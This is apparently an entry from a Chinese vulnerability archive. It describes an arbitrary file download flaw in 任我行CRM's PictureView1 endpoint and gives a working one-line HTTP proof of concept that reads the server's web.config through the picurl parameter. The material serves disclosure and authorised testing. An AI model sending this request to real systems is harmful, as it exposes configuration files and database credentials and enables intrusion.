---
title: 任我行crm PictureView1-任意文件下载
cve: ''
severity: 低危
type: 任意文件下载
vendor: ''
product: 任我行CRM
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-1667.html
biupoc_url: https://poc.biu.life/ti/DaaRMoUqL4lIcBUoNX_Ufu29UhdzxDBRGnHOF4b7a9w2lckH52vATHCpECk6CcoraW1KaxBeslk5mOqIs40Y6bIZJdLG
references:
- https://www.ddpoc.com/DVB-2021-1667.html
---

# 任我行crm PictureView1-任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DaaRMoUqL4lIcBUoNX_Ufu29UhdzxDBRGnHOF4b7a9w2lckH52vATHCpECk6CcoraW1KaxBeslk5mOqIs40Y6bIZJdLG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **漏洞类型**：任意文件下载
- **影响产品**：任我行CRM
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】任我行crm 【涉及版本】PictureView1 【漏洞描述】任我行crm任意文件下载，可下载系统、数据库配置文件，可以导致黑客顺利进入数据库或者系统的敏感信息。导致网站或者服务器沦陷。

## PoC

```http
GET /Common/PictureView1/?picurl=/web.config HTTP/1.1
```

独立文件：[`pocs/2021/2021_任我行crm-pictureview1-任意文件下载.http`](../../pocs/2021/2021_任我行crm-pictureview1-任意文件下载.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-1667.html
